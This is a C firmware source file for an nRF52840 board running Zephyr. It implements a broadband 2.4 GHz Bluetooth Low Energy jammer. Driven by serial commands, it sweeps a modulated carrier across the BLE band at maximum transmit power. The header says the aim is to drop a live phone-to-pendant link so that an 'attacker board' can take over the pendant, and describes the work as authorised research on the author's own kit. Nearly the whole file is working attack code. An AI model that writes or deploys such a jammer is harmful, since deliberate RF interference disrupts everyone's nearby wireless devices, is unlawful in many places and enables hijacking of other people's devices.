/*
 * Omi jammer - raw-radio broadband burst jammer (XIAO nRF52840, Zephyr, NO BT).
 *
 * A BLE stack cannot evict a connection it is not part of. To break a live
 * app<->pendant link we drive NRF_RADIO directly and sweep an RF carrier across
 * the 2.4 GHz band; hitting the connection's channels corrupts its packets until
 * it hits a supervision timeout and drops. The pendant then advertises again and
 * the attacker board (or this board, after switching modes) grabs it.
 *
 * Control over USB-CDC console:
 *   'j' = fire a timed burst (default ~3 s) then stop
 *   'c' = continuous jam until 's'
 *   's' = stop
 * 1200bps-touch on the console reboots into the UF2 bootloader (hands-free reflash)
 * but ONLY while not jamming (the jam loop owns the CPU during a burst).
 *
 * Authorised research on the owner's own devices. Deliberate RF interference:
 * run only against your own kit.
 */
#include <zephyr/kernel.h>
#include <zephyr/device.h>
#include <zephyr/drivers/gpio.h>
#include <zephyr/drivers/uart.h>
#include <zephyr/sys/reboot.h>
#include <zephyr/logging/log.h>
#include <hal/nrf_radio.h>
#include <hal/nrf_power.h>

LOG_MODULE_REGISTER(bugged_out_jammer, LOG_LEVEL_INF);

/* RGB LED (xiao_ble: led0=red, led1=green, led2=blue) */
static const struct gpio_dt_spec led_r = GPIO_DT_SPEC_GET(DT_ALIAS(led0), gpios);
static const struct gpio_dt_spec led_g = GPIO_DT_SPEC_GET(DT_ALIAS(led1), gpios);
static const struct gpio_dt_spec led_b = GPIO_DT_SPEC_GET(DT_ALIAS(led2), gpios);
static void led_set(bool r, bool g, bool b)
{
	gpio_pin_set_dt(&led_r, r);
	gpio_pin_set_dt(&led_g, g);
	gpio_pin_set_dt(&led_b, b);
}

#define ADAFRUIT_UF2_MAGIC 0x57
#define BURST_MS           3000
#define CH_DWELL_US        1500  /* time per channel: long enough to TX a full packet */

/* BLE occupies 2402..2480 MHz -> nrf frequency offset 2..80 (freq = 2400+offset) */
#define RF_LO 2
#define RF_HI 80
#define RF_STEP 2

/* a buffer of noise to transmit continuously (modulated jamming) */
static uint8_t jam_payload[255];

static void radio_prepare(void)
{
	for (int i = 0; i < (int)sizeof(jam_payload); i++) {
		jam_payload[i] = (uint8_t)(0xA5 ^ (i * 7));   /* non-trivial bit pattern */
	}
	NRF_RADIO->POWER = 1;
	nrf_radio_mode_set(NRF_RADIO, NRF_RADIO_MODE_BLE_1MBIT);
	nrf_radio_txpower_set(NRF_RADIO, NRF_RADIO_TXPOWER_POS8DBM);   /* loudest */

	/* fixed-length 255-byte packets, whitening on = broadband-ish noise, no CRC */
	NRF_RADIO->PCNF0 = 0;
	NRF_RADIO->PCNF1 = (RADIO_PCNF1_WHITEEN_Enabled << RADIO_PCNF1_WHITEEN_Pos) |
			   (3 << RADIO_PCNF1_BALEN_Pos) |
			   (sizeof(jam_payload) << RADIO_PCNF1_STATLEN_Pos) |
			   (sizeof(jam_payload) << RADIO_PCNF1_MAXLEN_Pos);
	NRF_RADIO->CRCCNF = 0;                     /* no CRC: just blast bits */
	NRF_RADIO->BASE0 = 0x12345678;
	NRF_RADIO->PREFIX0 = 0xAB;
	NRF_RADIO->TXADDRESS = 0;
	NRF_RADIO->PACKETPTR = (uint32_t)jam_payload;
	/* END->START keeps retransmitting packets back-to-back = continuous energy */
	NRF_RADIO->SHORTS = RADIO_SHORTS_READY_START_Msk | RADIO_SHORTS_END_START_Msk;
}

/* one full sweep of the band, transmitting continuous modulated noise on each
 * channel for CH_DWELL_US before hopping to the next. */
static void radio_sweep_once(void)
{
	for (uint16_t off = RF_LO; off <= RF_HI; off += RF_STEP) {
		NRF_RADIO->EVENTS_DISABLED = 0;
		nrf_radio_task_trigger(NRF_RADIO, NRF_RADIO_TASK_DISABLE);
		while (NRF_RADIO->EVENTS_DISABLED == 0) { /* wait for ramp-down */ }
		nrf_radio_frequency_set(NRF_RADIO, off);   /* 2400 + off MHz */
		nrf_radio_task_trigger(NRF_RADIO, NRF_RADIO_TASK_TXEN);
		k_busy_wait(CH_DWELL_US);
	}
}

static void radio_stop(void)
{
	nrf_radio_task_trigger(NRF_RADIO, NRF_RADIO_TASK_DISABLE);
}

static void maybe_touch_reboot(const struct device *cdc)
{
	uint32_t baud = 0;
	if (uart_line_ctrl_get(cdc, UART_LINE_CTRL_BAUD_RATE, &baud) == 0 && baud == 1200) {
		LOG_INF("1200bps touch: rebooting into UF2 bootloader");
		k_sleep(K_MSEC(50));
		nrf_power_gpregret_set(NRF_POWER, 0, ADAFRUIT_UF2_MAGIC);
		sys_reboot(SYS_REBOOT_COLD);
	}
}

int main(void)
{
	const struct device *cdc = DEVICE_DT_GET(DT_CHOSEN(zephyr_console));

	gpio_pin_configure_dt(&led_r, GPIO_OUTPUT_INACTIVE);
	gpio_pin_configure_dt(&led_g, GPIO_OUTPUT_INACTIVE);
	gpio_pin_configure_dt(&led_b, GPIO_OUTPUT_INACTIVE);
	led_set(false, true, false);   /* green = idle, armed */

	radio_prepare();
	LOG_INF("jammer ready. 'j'=%dms burst, 'c'=continuous, 's'=stop", BURST_MS);

	bool jamming = false;
	int64_t burst_until = 0;

	while (1) {
		unsigned char c;
		if (device_is_ready(cdc) && uart_poll_in(cdc, &c) == 0) {
			if (c == 'j') { jamming = true;  burst_until = k_uptime_get() + BURST_MS;
					LOG_INF("JAM burst %d ms", BURST_MS); }
			else if (c == 'c') { jamming = true;  burst_until = 0; LOG_INF("JAM continuous"); }
			else if (c == 's') { jamming = false; burst_until = 0; LOG_INF("JAM stop"); }
		}

		if (jamming) {
			led_set(true, false, false);  /* red = jamming */
			radio_sweep_once();           /* ~ (RF range/step) * dwell, blocks briefly */
			if (burst_until && k_uptime_get() >= burst_until) {
				jamming = false; burst_until = 0;
				radio_stop();
				led_set(false, true, false);
				LOG_INF("burst done");
			}
		} else {
			radio_stop();
			led_set(false, true, false);  /* green = idle */
			maybe_touch_reboot(cdc);      /* reflash only allowed while idle */
			k_sleep(K_MSEC(50));
		}
	}
	return 0;
}
